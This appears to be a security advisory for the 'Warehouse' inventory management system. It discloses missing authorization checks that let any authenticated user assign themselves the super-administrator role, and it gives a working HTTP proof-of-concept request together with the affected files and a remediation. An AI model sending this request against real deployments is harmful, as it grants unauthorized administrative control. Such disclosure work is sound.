# Warehouse — Arbitrary User Role Assignment (WH-VULN-003)

| Field | Value |
|-------|-------|
| **Vendor** | yeqifu |
| **Product** | Warehouse 仓库管理系统 |
| **Version** | 0.0.1-SNAPSHOT |
| **Type** | Improper Access Control |
| **CWE** | CWE-269 |
| **Authentication** | Low — any authenticated user |

## Summary

`saveUserRole(Integer uid, Integer[] ids)` and `saveRolePermission(Integer rid, Integer[] ids)` have no authorization checks. A normal user can assign role id=1 ("超级管理员") to themselves.

## Vulnerable code

**File:** `UserController.java:255-264`, `RoleController.java:161-165`

**Database:** `warehouse.sql` — `sys_role` id=1 is "超级管理员".

## Proof of Concept

```http
POST /user/saveUserRole?uid=4&ids=1 HTTP/1.1
Host: TARGET
Cookie: JSESSIONID=SESSION_AFTER_LISI_LOGIN
Connection: close


```

**Expected:** `{"code":200,"msg":"分配成功"}`

## Impact

Role-based access control bypass; combined with WH-VULN-001 grants full administrative capabilities.

## Remediation

`@RequiresPermissions("user:selectRole")`; validate that operator may manage target `uid`.

## References

- `POC_VERIFICATION_REPORT.md` §3
